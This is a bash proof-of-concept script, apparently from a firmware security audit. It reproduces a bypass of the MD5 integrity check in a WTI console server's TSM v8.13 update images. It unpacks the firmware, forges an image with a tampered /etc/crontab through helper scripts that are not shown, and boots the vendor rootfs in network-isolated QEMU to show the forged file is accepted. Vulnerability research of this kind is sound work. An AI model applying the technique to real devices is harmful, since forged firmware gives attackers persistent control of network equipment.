#!/usr/bin/env bash
# B09-01 (WTI Console Server TSM v8.13) - full reproduction of the emulation evidence:
#   unpack the uImage -> forge MD5 image files -> boot the unmodified vendor rootfs in
#   full-system QEMU -> run the vendor /bin/brmd5 on vendor / tampered / forged files.
# Everything is written under <report_dir>/_work (delete it afterwards). No network access is
# needed or possible for the VM (slirp restrict=on, no hostfwd).
# Usage: bash run_poc.sh <report_dir> [firmware.img]        (scratch root: $WORK, default <report_dir>/_work)
set -eu
RD=$(cd "$1" && pwd)
FW=${2:-/home/tangzhizhuo/FirmwareUpdateAudit/downloads/batch_09/wti/uimage_3352_128512_tsm_v8.13.img}
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
W=${WORK:-$RD/_work}; E=$W/emu
mkdir -p "$E"
sha256sum "$FW"
python3 -I "$RD/poc/unpack_uimage.py" "$FW" "$W/unpack" | tail -n 8
mkdir -p "$W/unpack/rootfs"
/usr/sbin/debugfs -R "rdump / $W/unpack/rootfs" "$W/unpack/ramdisk" > "$W/unpack/extract.log" 2>&1 || true
find "$W/unpack/rootfs" -xdev -type d -exec chmod u+rwx {} \;
find "$W/unpack/rootfs" -xdev -type f ! -readable -exec chmod u+r {} +
7z l -slt "$W/unpack/ramdisk" > "$W/unpack/metadata" 2>/dev/null
# data block of /etc/crontab inside the ext2 ramdisk: debugfs -R "blocks /etc/crontab" ramdisk
python3 -I "$RD/poc/forge_md5_image.py" "$FW" "$W/forge" "$W/unpack/rootfs/etc/crontab" 197551
python3 -I "$RD/poc/emu/prep_payload.py" "$W/forge" "$FW" "$E/payload"
python3 -I "$RD/poc/emu/build_initramfs.py" "$W/unpack" "$RD/poc/emu" "$E/payload" "$HOME/datasets/kernels/arm_virt/modules"
python3 -I "$RD/poc/emu/run_qemu.py" "$W/unpack" "$E/run1" 420
echo "--- guest.log (lab output on the virtio console) is in $E/run1/guest.log ---"
pgrep -a qemu-system | grep -F -- "$RD/" && echo "LEFTOVER VM" || echo "no lab QEMU process left"
